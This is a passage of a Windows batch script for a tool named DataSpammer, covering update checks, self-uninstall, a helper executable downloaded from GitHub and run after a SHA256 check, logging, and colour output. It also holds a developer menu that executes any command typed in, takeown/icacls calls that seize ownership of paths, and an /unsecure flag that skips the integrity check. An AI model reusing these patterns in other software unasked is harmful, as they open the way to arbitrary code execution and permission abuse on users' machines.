::-------------------------------------------------------------------------
::-------------------------------------------------------------------------


:fast_git_update    
    :: Fast Update
    echo Checking for Updates...
    set "latest_version="
    set "api_tmp=%temp%\ds_apianswer.txt"
    curl -s %api_url% > "%api_tmp%"
    call :sys_lt 2
    if exist "%api_tmp%" (
        for /f "tokens=2 delims=:, " %%a in ('findstr /R /C:"\"tag_name\"" "%api_tmp%"') do (
            set "latest_version=%%a"
        )
        del "%api_tmp%" >nul 2>&1
    )
    if not defined latest_version (
        echo Could not reach GitHub API to check for updates.
        exit /b 1
    )
    set "latest_version=%latest_version:"=%"

    if "%latest_version%" equ "%current_script_version%" (
        set "uptodate=up"
    ) else (
        set "uptodate=%current_script_version%"
    )

    if "%uptodate%"=="up" (
        echo The Script is up-to-date [Version:%latest_version%]
    ) else (
        echo Your Script is outdated [Newest Version: %latest_version% Script Version:%current_script_version%]
    )
    exit /b %errorlevel%


:sys_delete_script  
    %cls.debug%
    reg query "HKCU\Software\DataSpammer" /v scoopinstall >%destination21% && (
        call :color _Green "Detected Scoop installed Script." okay
        call :color _Red "Remove Script manually by running ^'scoop remove dataspammer^' " error
        pause
        echo Exiting...
        goto cancel
    )
    echo: 
    call :sys_lt 1
    echo You are about to delete the whole script. Are you sure?
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [1] Yes, Delete the Whole Script
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [2] Open the Github-Repo
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [3] No Go Back
    call :sys_lt 1
    echo:
    echo:
    choice /C 123S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto sys_delete_script_check_elevation
        if %_erl%==2 explorer %repo_url% && goto sys_delete_script
        if %_erl%==3 goto menu
        if %_erl%==4 call :standby
    goto sys_delete_script


:sys_delete_script_check_elevation
    net session >%destination21%
    if %errorLevel% == 0 ( 
        goto sys_delete_script_confirmed 
    ) else ( 
        echo The Script is not running as Administrator. Please start the Script as Administrator in order to delete it.
        call :sys_lt 4
        explorer "%~dp0"
        goto cancel
    )
   

:sys_delete_script_confirmed
    call :ensure_writable "%~dp0" dir
    if exist "%~dp0\LICENSE" del /F /Q "%~dp0\LICENSE" >nul 2>&1
    if exist "%~dp0\README.md" del /F /Q "%~dp0\README.md" >nul 2>&1

    if exist "%ProgramData%\Microsoft\Windows\Start Menu\Programs\DataSpammer.lnk" erase "%ProgramData%\Microsoft\Windows\Start Menu\Programs\DataSpammer.lnk" >nul 2>&1
    if exist "%AppData%\Microsoft\Windows\Start Menu\Programs\DataSpammer.lnk" erase "%AppData%\Microsoft\Windows\Start Menu\Programs\DataSpammer.lnk" >nul 2>&1
    if exist "%USERPROFILE%\Desktop\DataSpammer.lnk" erase "%USERPROFILE%\Desktop\DataSpammer.lnk" >nul 2>&1

    set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    if defined ProgramFiles(x86) (
        set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    )
    reg delete "%RegPath%" /f >%destination21%

    if exist "%userprofile%\Documents\DataSpammerLog\" del /S /Q "%userprofile%\Documents\DataSpammerLog" >nul 2>&1
    if exist "%LOCALAPPDATA%\DataSpammer\" rd /S /Q "%LOCALAPPDATA%\DataSpammer" >nul 2>&1
    reg delete "HKCU\Software\DataSpammer" /f >%destination21%
    ASSOC .dts= >nul 2>&1
    FTYPE dtsfile= >nul 2>&1
    if exist "%~dp0\%script_name%.%ending%" del /F /Q "%~dp0\%script_name%.%ending%" >nul 2>&1
    call :color _Green "DataSpammer was successfully deleted." okay
    goto cancel


:restart_script
    :: Restart Script
    :: Clear CHCP to prevent display issues
    set "chcp="
    call :log Restarting_Script WARN
    if exist "%~dp0\dataspammer.lock" erase "%~dp0\dataspammer.lock" >%destination21%
    if defined lock_dir if exist "%lock_dir%dataspammer.lock" erase "%lock_dir%dataspammer.lock" >%destination21%
    if exist "%~dp0\server.exe" ("%~dp0\server.exe" send exit)
    start %elevPath% cmd.exe /c "%~f0" %b_flag%%v_flag%%u_flag%
    goto cancel


:monitor
    cls
    :: Check if Server.exe is present, if not download it and check hash
    if not exist "%~dp0\server.exe" (
        %cls.debug%
        :: Download Server.exe and Hash
        call :color _Green "Downloading server.exe" pending
        bitsadmin /transfer upd "https://github.com/PIRANY1/SFPS/raw/refs/heads/main/bin/server.exe" "%temp%\server.exe" >nul
        if errorlevel 1 (
            %errormsg%
            call :color _Red "Download failed. " error
            exit /b 1
        )   
        call :color _Green "Downloading Hash" pending
        bitsadmin /transfer upd "https://github.com/PIRANY1/SFPS/raw/refs/heads/main/bin/server.exe.sha256" "%temp%\server.exe.sha256" >nul
        if errorlevel 1 (
            %errormsg%
            call :color _Red "Download failed. " error
            exit /b 1
        )  
        :: Compute Hashes
        call :hash_gen sha256_actual file "%temp%\server.exe"
        for /f "tokens=1" %%H in ("%temp%\server.exe.sha256") do (
            set sha256_expected=%%H
        )

        :: Compare Hashes
        if "%sha256_expected%" neq "%sha256_actual%" (
            %errormsg%
            call :color _Red "Download failed. " error
            call :color _Yellow "Hash mismatch! Expected: %sha256_expected%, but got: %sha256_actual%" warning
            goto menu
        )
            
        :: Move Server.exe    
        %move_short% /Y "%temp%\server.exe" "%~dp0\server.exe" 
        if errorlevel 1 (
            %errormsg%
            call :color _Red "Failed to move server.exe to script directory." error
            exit /b 1
        )
        call :color _Green "server.exe installed successfully." okay
        
    ) else (
        call :color _Green "FIFO Module exists" okay
    )

    :: Start Server.exe 
    call :color _Green "Starting SFPS Server.exe" pending
    "%~dp0\server.exe" init >nul
    echo Main Thread PID: %~2
    set "counter_monitor=1"

    :sfps_loop
    for /f "tokens=1-3 delims=:." %%a in ("%time%") do set formatted_time=%%a:%%b:%%c
    for /f "delims=" %%A in ('"%~dp0\server.exe" get -t') do set "OUTPUT=%%A"
    if /i "%OUTPUT:~-4%"=="exit" (
        call :color _Yellow "Main Thread Closed. Exiting..." warning
        "%~dp0\server.exe" exit
        pause
        goto cancel
    ) else (
        if not "%OUTPUT%"=="" (
            echo %OUTPUT% 
            set "OUTPUT="
        ) 
    )

    :: Only Check Every second Loop to reduce CPU Usage and to reduce the chance of a false positive that the Main Thread is crashed.
    set /a counter_monitor+=1
    if "%counter_monitor%"=="2" (
        set "counter_monitor=0"
        tasklist /FI "PID eq %~2" | find "%~2" >nul
        if not "%errorlevel%"=="0" (
            call :color _Red "Main Thread Closed Unexpectedly. Exiting..." error
            "%~dp0\server.exe" exit
            pause
            goto cancel
        )
    )
    timeout 1 /NOBREAK >nul
    goto sfps_loop
    goto cancel
    exit /b 0



:developer_options
    %cls.debug%
    title Developer Options - DataSpammer
    echo Developer Options - %PID%
    echo:
    echo [1] Custom Goto
    echo:
    echo [2] @ECHO ON
    echo:
    echo [3] Set a Variable 
    echo:
    echo [4] Restart the Script (Variables will be kept)
    echo:
    echo [5] List all :Labels
    echo:
    echo [6] List all Settings
    echo:
    echo [7] Custom Code
    echo:
    echo [8] Go Back
    echo 
    choice /C 12345678S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            echo List all Call Signs?
            choice /C YN /M "(Y)es / (N)o"
                set _erl=!errorlevel!
                if !_erl!==1 (
                    cd /d "%~dp0"
                    call :color _Green "Listing all :Signs in the Script" okay
                    echo: 
                    for /f "delims=" %%a in ('findstr /b ":" "%script_name%.%ending%" ^| findstr /v "^::" ^| findstr /v "^:REM"') do ( echo %%a )
                    echo:
                    set /P jumpto=Enter the Call Sign:
                    goto !jumpto! 
                )
                if !_erl!==2 %cls.debug% && set /P jumpto=Enter the Call Sign: && goto !jumpto!
        )
        if %_erl%==2 @echo on && %cls.debug% && goto developer_options
        if %_erl%==3 set /P var=Enter the Variable Name: && set /P value=Enter the Value: && set "!var!=!value!" && %cls.debug% && goto developer_options
        if %_erl%==4 goto top
        if %_erl%==5 (
            cd /d "%~dp0"
            call :color _Green "Listing all :Signs in the Script" okay
            echo: 
            for /f "delims=" %%a in ('findstr /b ":" "%script_name%.%ending%" ^| findstr /v "^::" ^| findstr /v "^:REM"') do ( echo %%a )
            pause
            %cls.debug%
            goto developer_options
        )
        if %_erl%==6 (
            echo Monitoring: %monitoring%
            echo Script Version: %current_script_version%
            echo Logging: %logging%
            echo Color: %color%
            echo Default Filename: %default-filename%
            echo Update: %update%
            echo Elevation: %elevation%
            pause
        )
        if %_erl%==7 (
            echo Enter the Code to Execute:
            set /P code=Code:
            echo Executing: !code!
            !code!
            pause
        )
        if %_erl%==8 goto settings  
        if %_erl%==9 call :standby
    goto developer_options




:sys_new_update_installed
    :: Renew Version Registry Key
    set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    if defined ProgramFiles(x86) (
        set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    )
    reg delete "%RegPath%" /v "DisplayVersion" /f >%destination21%
    reg add "%RegPath%" /v "DisplayVersion" /d "%current_script_version%" /f >%destination21%
    reg delete "HKCU\Software\DataSpammer" /v Version /f >%destination21% 
    reg add "HKCU\Software\DataSpammer" /v Version /t REG_SZ /d "%current_script_version%" /f >%destination21%

    call :color _Green "Updated Registry Keys to Version: %current_script_version%" okay
    call :log Updated_Script_Version:%current_script_version% INFO
    call :log Errorlevel_after_Update:_%errorlevel% INFO
    call :color _Green "Successfully Updated to %current_script_version%" okay

    call :reg_hash_check_clear

    pause
    call :color _Yellow "Restarting..." warning
    pause
    call :sys_lt 4 count
    pause
    goto restart_script

:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: ------------------------------------------------- Functions --------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------

:verify_command
    :: :verify_command <function> <return> <command>
    :: Checks if a required command is available in the system (current dir or PATH).
    :: If found → returns 0, otherwise shows an error message and returns 1.
    ::
    :: Arguments:
    ::   <function> - The name of the calling function (for context in error messages)
    ::   <return>   - The variable to store the return code (not directly used here)
    ::   <command>  - The command to verify (e.g., 'curl', 'ssh', 'git')
    ::
    :: Example:
    ::   call :verify_command "upload_files" "ret" "curl"
    ::   if errorlevel 1 echo Curl not found! Aborting...

    setlocal 
    call :check_args :verify_command "%~1" "%~2"
    set "function=%~1"
    set "command=%~2"

    echo Verifying Command: %command% Args: %* >%destination%
    for /f "delims=" %%a in ('where %command% >%destination%') do ( set "where_%command%=%%a" )  
    if defined where_%command% (
        endlocal & exit /b 0
    ) else (
        call :color _Red "The command '%command%' required for '%function%' is not available. Please install it and try again." error
        call :color _Yellow "Returning to Menu." warning
        pause & endlocal & exit /b 1
    )
    endlocal

:: ------------------------------
:: :filename.check
:: Prompts the user to enter a filename.
:: Verifies that the filename is valid using :fd.check.
::
:: Arguments:
::   %1 - Variable name (key) to store the user's input
::   %2 - Prompt message to display to the user
::
:: Example:
::   call :filename_check myfile "Enter the target filename: "
::   echo You entered: !myfile!
::
:: Returns:
::   errorlevel 0 if the directory exists and is writable
::   errorlevel 1 if not (loop will re-prompt)
:: ------------------------------

:filename_check
    call :check_args :filename_check "%~1" "%~2"
    set "key=%~1"
    set "prompt=%~2"

    if defined default-filename (
        set "!key!=!default-filename!"
        exit /b 0
    )

    :filename_check_sub
    set /p "!key!=!prompt!"

    if not defined !key! (
        call :color _Red "No filename specified. Please provide a filename." error
        goto filename_check_sub
    )

    for /f "delims=" %%A in ('echo !%key%!') do set "f.path=%%A"

    call :fd_check file "!f.path!"
    if "!errorlevel!"=="1" (
        goto filename_check_sub
    )

    call :color _Green "The filename !f.path! is valid." okay
    exit /b 0

:fd_check

    :: Check if a File or a Directory has a valid syntax
    :: Example:
    :: call :fd_check file thisisinvalid//.txt
    :: call :fd_check directory "C:\this\is\invalid\:?.txt"
    call :check_args :fd_check "%~1" "%~2"
    set "type=%~1"
    set "filepath=%~2"
    if "%type%"=="file" (
        echo.%filepath%| findstr /R "[\\/:*?\"<>|]" >nul
        if %errorlevel%==0 (
            %errormsg%
            call :color _Red "Invalid characters found in filename: %filepath%" error
            exit /b 1
        )
    ) else if "%type%"=="directory" (
        for %%F in ("%filepath%") do (
            echo.%%~nF| findstr /R "[\\/:*?\"<>|]" >nul
            if not errorlevel 1 (
                %errormsg%
                call :color _Red "Invalid characters found in directory: %%~nF" error
                exit /b 1
            )
        )        
    )
    exit /b 0

:: ------------------------------
:: :directory.input
:: Prompts the user to enter a directory path.
:: Verifies that the directory exists and is writable using :ensure_writable.
:: ------------------------------


:directory_input

    call :check_args :directory_input "%~1" "%~2"
    set "key=%~1"
    set "prompt=%~2"
    
    :directory_input_sub
    set /p "!key!"="!prompt!"
    
    if not defined !key! (
        call :color _Red "No directory specified. Please provide a directory." error
        goto directory_input_sub
    )
    
    set "dir.path=!%key%!"
    call :fd_check directory "%dir.path%"
    if errorlevel 1 goto directory_input_sub
    call :ensure_writable "%dir.path%" dir "%key%"
    if errorlevel 1 (
        goto directory_input_sub
    )
    
    call :color _Green "The directory !%key%! exists and is writable." okay
    exit /b 0


:: ------------------------------
:: :rw_check
:: Checks whether the given directory exists and is writable.
:: Arguments:
::   %1 - Full path to the directory to test
::   %2 - Optional: "silent" to suppress error output
:: ------------------------------
:rw_check

    set "rw.path=%~1"
    if "%rw.path:~-1%"=="\" if not "%rw.path:~-2%"==":\" set "rw.path=%rw.path:~0,-1%"
    set "rw.silent=%~2"
    set "testfilename=tmpcheck_%random%_%random%"
    set "testfile=%rw.path%\%testfilename%.tmp"
    if not exist "%rw.path%\" (
        if /I not "%rw.silent%"=="silent" call :color _Red "The directory %rw.path% does not exist." error
        exit /b 1
    )
    echo. > "%testfile%" 2>nul || (
        if /I not "%rw.silent%"=="silent" call :color _Red "Could not create a temporary file in the directory %rw.path%." error
        exit /b 1
    )

    ren "%testfile%" "%testfilename%.locked" 2>nul || (
        if /I not "%rw.silent%"=="silent" call :color _Red "The directory %rw.path% is not writable." error
        del "%testfile%" 2>nul
        exit /b 1
    )

    del "%rw.path%\%testfilename%.locked" 2>nul
    call :color _Green "The directory %rw.path% exists and is writable." okay >%destination%
    exit /b 0


:: ------------------------------
:: :ensure_writable
:: Automatically fixes missing directories, read-only attributes, and NTFS ACL
:: permissions before falling back to a safe user-writable path if needed.
::
:: Arguments:
::   %1 - Target path (directory or file)
::   %2 - Type: "dir" or "file" (defaults to "dir")
::   %3 - Optional variable name to receive the resolved writable path
::   %4 - Optional fallback directory if permissions cannot be repaired
::
:: Returns:
::   errorlevel 0 if writable (or fallback succeeded), 1 if still not writable
:: ------------------------------
:ensure_writable
    setlocal EnableDelayedExpansion
    set "_ew_target=%~1"
    set "_ew_type=%~2"
    if not defined _ew_type set "_ew_type=dir"
    set "_ew_outvar=%~3"
    set "_ew_fallback=%~4"
    set "_ew_file="
    set "_ew_filename="

    if /I "%_ew_type%"=="file" (
        for %%I in ("%_ew_target%") do (
            set "_ew_dir=%%~dpI"
            set "_ew_filename=%%~nxI"
        )
        set "_ew_file=%_ew_target%"
    ) else (
        set "_ew_dir=%_ew_target%"
    )

    if "!_ew_dir:~-1!"=="\" if not "!_ew_dir:~-2!"==":\" set "_ew_dir=!_ew_dir:~0,-1!"

    if not exist "!_ew_dir!\" (
        mkdir "!_ew_dir!" >nul 2>&1
    )

    call :rw_check "!_ew_dir!" silent
    if not errorlevel 1 (
        if /I "%_ew_type%"=="file" if exist "!_ew_file!" (
            attrib -r -s -h "!_ew_file!" >nul 2>&1
            icacls "!_ew_file!" /grant "%USERNAME%:F" /C /Q >nul 2>&1
        )
        if defined _ew_outvar (
            endlocal & set "%_ew_outvar%=%_ew_target%" & exit /b 0
        )
        endlocal & exit /b 0
    )

    :: Attempt automatic permission repair
    if exist "!_ew_dir!\" (
        attrib -r -s -h "!_ew_dir!" >nul 2>&1
        icacls "!_ew_dir!" /grant "%USERNAME%:(OI)(CI)F" /C /Q >nul 2>&1
        if /I "%_ew_type%"=="file" if exist "!_ew_file!" (
            attrib -r -s -h "!_ew_file!" >nul 2>&1
            icacls "!_ew_file!" /grant "%USERNAME%:F" /C /Q >nul 2>&1
        )
        call :rw_check "!_ew_dir!" silent
        if not errorlevel 1 (
            call :color _Yellow "Automatically repaired write permissions for: !_ew_dir!" warning
            if defined _ew_outvar (
                endlocal & set "%_ew_outvar%=%_ew_target%" & exit /b 0
            )
            endlocal & exit /b 0
        )

        :: If running elevated, try taking ownership and granting permissions
        net session >nul 2>&1
        if not errorlevel 1 (
            takeown /F "!_ew_dir!" >nul 2>&1
            icacls "!_ew_dir!" /grant "%USERNAME%:(OI)(CI)F" /C /Q >nul 2>&1
            if /I "%_ew_type%"=="file" if exist "!_ew_file!" (
                takeown /F "!_ew_file!" >nul 2>&1
                icacls "!_ew_file!" /grant "%USERNAME%:F" /C /Q >nul 2>&1
            )
            call :rw_check "!_ew_dir!" silent
            if not errorlevel 1 (
                call :color _Yellow "Took ownership and repaired permissions for: !_ew_dir!" warning
                if defined _ew_outvar (
                    endlocal & set "%_ew_outvar%=%_ew_target%" & exit /b 0
                )
                endlocal & exit /b 0
            )
        )
    )

    :: Fallback to user-writable path if provided
    if defined _ew_fallback (
        set "_ew_fb=!_ew_fallback!"
        if "!_ew_fb:~-1!"=="\" if not "!_ew_fb:~-2!"==":\" set "_ew_fb=!_ew_fb:~0,-1!"
        if not exist "!_ew_fb!\" mkdir "!_ew_fb!" >nul 2>&1
        attrib -r -s -h "!_ew_fb!" >nul 2>&1
        icacls "!_ew_fb!" /grant "%USERNAME%:(OI)(CI)F" /C /Q >nul 2>&1
        call :rw_check "!_ew_fb!" silent
        if not errorlevel 1 (
            if /I "%_ew_type%"=="file" (
                set "_ew_result=!_ew_fb!\!_ew_filename!"
            ) else (
                set "_ew_result=!_ew_fb!"
            )
            call :color _Yellow "Write blocked for '!_ew_dir!', using fallback: !_ew_result!" warning
            if defined _ew_outvar (
                for /f "delims=" %%R in ("!_ew_result!") do (
                    endlocal & set "%_ew_outvar%=%%R" & exit /b 0
                )
            )
            endlocal & exit /b 0
        )
    )

    call :color _Red "Failed to make path writable: !_ew_dir!" error
    endlocal & exit /b 1



:: Download the hash list from GitHub and compare it with the local script's hash to ensure integrity.
:: If the Download fails, it will use the previously downloaded hash list if available. If the local script's hash does not match any in the list, it will warn the user and exit.

:hash_check
    call :log Hash_Check INFO
    if defined unsecure (
        call :color _Red "Unsecure Mode Detected, Skipping Hash Check" warning
        call :sys_lt 2
        exit /b 0
    )
    if "%current_script_version%"=="development"  (
        call :color _Yellow "Development Version Detected, Skipping Hash Check" warning
        call :sys_lt 2
        exit /b 0
    )
    if "%dev_env%"=="1" (
        call :color _Yellow "Development Directory Detected, Skipping Hash Check" warning
        call :sys_lt 2
        exit /b 0
    )

    set "current_proc=%~f0"

    for /f "delims=" %%h in ('%powershell_short% -NoProfile -Command "(Get-FileHash '%current_proc%' -Algorithm SHA256).Hash"') do set "current_script_hash=%%h"
    echo SHA256 of current script: %current_script_hash% >%destination%
    call :log Current_Script_Hash:%current_script_hash% INFO

    set "hashlist=%TEMP%\dataspammer_hash.list"
    curl -s -o "%hashlist%" "https://raw.githubusercontent.com/PIRANY1/DataSpammer/refs/heads/%branch%/.github/dataspammer-hash.list" >%destination%

    if not exist "%hashlist%" (
        if exist "%TEMP%\dataspammer_hash.list.previous" (
            move /Y "%TEMP%\dataspammer_hash.list.previous" "%hashlist%" >%destination%
        ) else (
            %errormsg%
            call :color _Red "Error downloading hash list." error
            exit /b 1
        )
    ) else (
        for %%A in ("%hashlist%") do if "%%~zA"=="0" (
            if exist "%TEMP%\dataspammer_hash.list.previous" (
                move /Y "%TEMP%\dataspammer_hash.list.previous" "%hashlist%" >%destination%
            ) else (
                %errormsg%
                call :color _Red "Error downloading hash list." error
                exit /b 1
            )
        )
    )

    set "found=0"
    set /a counter=1

    for /f "usebackq delims=" %%a in ("%hashlist%") do (
        echo Comparing Attempt !counter!. > "%destination%"
        echo Remote Hash: %%a >> "%destination%"
        echo Local  Hash: %current_script_hash% >> "%destination%"
        echo. >> "%destination%"

        if /i "%%a"=="%current_script_hash%" (
            set "found=1"
            goto hash_found
        ) else (
            set /a counter+=1
        )
    )

    :hash_found
    if "%found%"=="1" (
        call :color _Green "The local script matches the remote version." okay
        move /Y "%hashlist%" "%TEMP%\dataspammer_hash.list.previous" >%destination%
        exit /b 0
    ) else (
        %errormsg%
        call :color _Red "The GitHub version of the script differs from your local version." error
        call :color _Yellow "This could be due to a failed update or manual modifications." warning
        call :color _Green "Run the script with the /unsecure flag to skip this check." okay
        move /Y "%hashlist%" "%TEMP%\dataspammer_hash.list.previous" >%destination%
        echo Pausing for 10 Seconds...
        timeout /t 10 >nul
        goto cancel
    )
    exit /b


:: =====================================
:: Color Function
:: Supported Emojis: okay, error, warning, info, pending, debug ( ✅, ❌, ⚠️, ℹ️, ⌛, 🛠️ ️ ) 
:: Example: call :color _Red "This is red text" okay -> ✅ This is red text
::
:: Supported Colors:
::   Black, Red, Green, Yellow, Blue, Magenta, Cyan, Gray, White
::   _Black, _Red, _Green, _Yellow, _Blue, _Magenta, _Cyan, _Gray, _White
::   BrightRed, BrightGreen, BrightYellow, BrightBlue, BrightMagenta, BrightCyan, BrightWhite
::   _BrightRed, _BrightGreen, _BrightYellow, _BrightBlue, _BrightMagenta, _BrightCyan, _BrightWhite
::
:: Color prefix explanation:
::   Without "_" → dark text on light background
::   With "_"    → bright text on dark background
::
:: Examples:
::   call :color Red   "Red text on light background"
::   call :color _Red  "Red text on dark background"
:: =====================================

:color
    :: Parameter: color text [emoji-keyword]
    setlocal EnableDelayedExpansion
    set "color.func=%~1"
    set "emoji.key=%~3"

    shift
    set "text=%~1" 
    set "text=!text:"=!" 

    :: Check if ANSI support is enabled
    if not "%_NCS%"=="1" (
        echo %text%
        exit /b
    )

    ::for %%F in (Red Gray Green Blue White _Red _White _Green _Yellow) do (
    ::    set "text=!text:%%F=!"
    ::)

    :: Ugly Code, works tho
    if "%is_compiled%"=="0" (
        if "%chcp%"=="65001" (
            if "!emoji.key!"=="" (
                set "emoji="
            ) else (
                if /I "!emoji.key!"=="okay" set "emoji=✅ "
                if /I "!emoji.key!"=="error" set "emoji=❌ "
                if /I "!emoji.key!"=="warning" set "emoji=⚠️ "
                if /I "!emoji.key!"=="info" set "emoji=ℹ️ "
                if /I "!emoji.key!"=="pending" set "emoji=⌛ "
                if /I "!emoji.key!"=="debug" set "emoji=🛠️ "
            )
        ) else (
            set "emoji="
        )
    ) else (
        set "emoji="
    )

    if "!text:~0,1!"==" " (
        set "text=!text:~1!"
    )
    
    :: Lookup Table for Color Codes
    for %%F in (
        Black Red Green Yellow Blue Magenta Cyan Gray White
        _Black _Red _Green _Yellow _Blue _Magenta _Cyan _Gray _White
        BrightRed BrightGreen BrightYellow BrightBlue BrightMagenta BrightCyan BrightWhite
        _BrightRed _BrightGreen _BrightYellow _BrightBlue _BrightMagenta _BrightCyan _BrightWhite
    ) do (
        if /I "%color.func%"=="%%F" (
            set "code=!%%F!"
        )
    )

    :: When no Valid Color Code is found, exit with normal output
    if not defined code (
        echo %text%
        exit /b
    )
    
    :: Color output
    <nul set /p "=!esc![!code!!emoji!!text!!esc![0m"
    echo:

    exit /b 0



:check_NCS
    :: ===============================
    :: Function: check for NCS Support
    :: ===============================
    
    set "_NCS=1"
    
    :: Get Windows Build
    set "winbuild="
    for /f "tokens=6 delims=[]. " %%G in ('ver') do set "winbuild=%%G"
    
    :: Disable NCS for Old Builds
    if %winbuild% LSS 10586 set "_NCS=0"
    
    :: Check ForceV2 from Registry
    if %winbuild% GEQ 10586 (
        reg query "HKCU\Console" /v ForceV2 %nul2% | find /i "0x0" %nul1% && (
            set "_NCS=0"
        )
    )

    :: "Bright"  → brighter background colors (high visibility)
    :: "_Bright" → bright text on black background
    :: No "_"  → colored background + light text
    :: With "_" → black background + colored text
    if "%_NCS%"=="1" (
        set "Black=40;97m"
        set "Red=41;97m"
        set "Green=42;97m"
        set "Yellow=43;97m"
        set "Blue=44;97m"
        set "Magenta=45;97m"
        set "Cyan=46;97m"
        set "Gray=100;97m"
        set "White=107;30m"

        set "_Black=40;90m"
        set "_Red=40;91m"
        set "_Green=40;92m"
        set "_Yellow=40;93m"
        set "_Blue=40;94m"
        set "_Magenta=40;95m"
        set "_Cyan=40;96m"
        set "_Gray=40;37m"
        set "_White=40;97m"

        set "BrightRed=101;97m"
        set "BrightGreen=102;97m"
        set "BrightYellow=103;97m"
        set "BrightBlue=104;97m"
        set "BrightMagenta=105;97m"
        set "BrightCyan=106;97m"
        set "BrightWhite=107;30m"

        set "_BrightRed=40;91m"
        set "_BrightGreen=40;92m"
        set "_BrightYellow=40;93m"
        set "_BrightBlue=40;94m"
        set "_BrightMagenta=40;95m"
        set "_BrightCyan=40;96m"
        set "_BrightWhite=40;97m"
    )
    exit /b
    


:sys_lt
    setlocal EnableDelayedExpansion
    :: Wait for a given time, supports wait.exe
    :: Delay until execution is ca. 300-500ms 
    if exist "%~dp0\wait.exe" ( 
        set /a "wait_time=%~1 * 500"
        "%~dp0\wait.exe" -s %wait_time%ms
    )
    if /i "%~2"=="timeout" (
        "%timeout%" /t %~1 >nul
    )
    if /i "%~2"=="count" (
        for /L %%i in (%~1,-1,0) do (
            set "msg=Waiting, %%i seconds remaining..."
            call :color _Blue "!msg!" pending
            "%timeout%" /t 1 >nul
        )
        echo:
    ) else (
        set /a "wait_time=%~1 * 500"
        "%ping%" -n 1 -w %wait_time% 127.0.0.1 >nul
    )
    endlocal
    exit /b 0


:parse_settings
    :: Parse Settings from Registry
    set "ignoreKeys=Token UsernameHash Version Installed PasswordHash scoopinstall"
    set "settings.count=0"
    :: Read Registry keys from HKCU\Software\DataSpammer
    for /f "skip=2 tokens=1,2,*" %%A in ('reg query "HKCU\Software\DataSpammer" 2^>nul') do (
        set "key=%%A"
        set "value=%%C"
        
        set "ignore=false"
        for %%k in (%ignoreKeys%) do (
            if /i "!key!"=="%%k" set "ignore=true"
        )

        if /i "!ignore!"=="false" (
            set "!key!=!value!"
            set /a "settings.count+=1"
        )
    )
     
    if not defined logging set "logging=1"
    if not defined elevation set "elevation=pwsh"
    if not defined verbose set "verbose=0"
    if not defined color set "color=0F"
    if not defined chcp set "chcp=65001"

    for /f "tokens=2 delims=:" %%A in ('chcp') do (
        set "chcp.value=%%A"
    )
    set "chcp.value=!chcp.value: =!"
    set "chcp.clean=!chcp.value:.=!"
    if not defined chcp set "chcp=!chcp.clean!"

    call :color _Green "Successfully parsed %settings.count% settings from the registry." okay
    exit /b 0

:log
    :: ==========================================================
    :: Logging Function
    :: ----------------------------------------------------------
    :: Usage:
    ::   call :log Message (LOGLEVEL)  <- LOGLEVEL is optional
    ::
    :: Log Levels:
    ::   INFO   - Normal actions (e.g. Opened menu Foo Bar)
    ::   WARN   - Important changes (e.g. Changed setting Foo Bar)
    ::   ERROR  - Errors and failures
    ::   DEBUG  - Debug information
    ::   Custom log levels can be added if needed
    ::
    :: Notes:
    ::   - In the logfile, "_" and "-" are replaced with spaces
    ::   - Emoji output requires UTF-8 (chcp 65001)
    :: ==========================================================
    
    
    :: Pre Checks
    if "%loggingcheck%" == "0" exit /b 0
    if "%logging%"=="0" exit /b 0
    if "%monitoring%"=="1" (
        if "%monitor_init%"=="1" (
            "%~dp0server.exe" send "%~1" 
        )
    )
    if "%logging%"==2 if "%~2"=="INFO" exit /b 0

    
    :: Log with Emoji
    if "%chcp%"=="65001" (
        if "%~2"=="WARN" (
            set "emoji_log=⚠️ %~2"
        ) else if "%~2"=="ERROR" (
            set "emoji_log=❌ %~2"
        ) else if "%~2"=="INFO" (
            set "emoji_log=ℹ️ %~2"
        ) else (
            set "emoji_log=%~2"
        )
    ) else (
        set "emoji_log=%~2"
    )

    :: Cleanup Content
    set "log.content=%~1"
    set "log.content.clean=%log.content%"
    set log.content.clean=%log.content.clean:_= %
    set log.content.clean=%log.content.clean:-= %

    if not defined logfile set "logfile=DataSpammer.log"
    if not defined folder set "folder=%USERPROFILE%\Documents\DataSpammerLog"
    if not exist "!folder!\" (
        call :ensure_writable "!folder!" dir folder "%LOCALAPPDATA%\DataSpammer\Logs"
    )

    for /f "tokens=1-3 delims=:." %%a in ("%time%") do set formatted_time=%%a:%%b:%%c
    (echo [ DataSpammer / %emoji_log% ][%date% - %formatted_time%]: %log.content.clean% >> "!folder!\!logfile!") 2>nul
    if errorlevel 1 (
        call :ensure_writable "!folder!\!logfile!" file _log_fallback "%LOCALAPPDATA%\DataSpammer\Logs"
        if not errorlevel 1 (
            for %%L in ("!_log_fallback!") do set "folder=%%~dpL"
            if "!folder:~-1!"=="\" set "folder=!folder:~0,-1!"
            (echo [ DataSpammer / %emoji_log% ][%date% - %formatted_time%]: %log.content.clean% >> "!folder!\!logfile!") 2>nul
        )
    )
    :: If Verbose is On Display Log to Screen
    if "%verbose%"=="1" call :color _Blue "Writing Log: [ DataSpammer / %emoji_log% ][%date% - %formatted_time%]: %log.content.clean%" info
    exit /b %errorlevel%
    


:update_config
    :: ==========================================================
    :: Configuration Update Function
    :: ----------------------------------------------------------
    :: Allows changing a registry-based configuration value.
    ::
    :: Usage Examples:
    ::
    :: Interactive Change (asks user for input):
    ::   call :update_config "default-filename" "Enter the filename to use:" ""
    ::
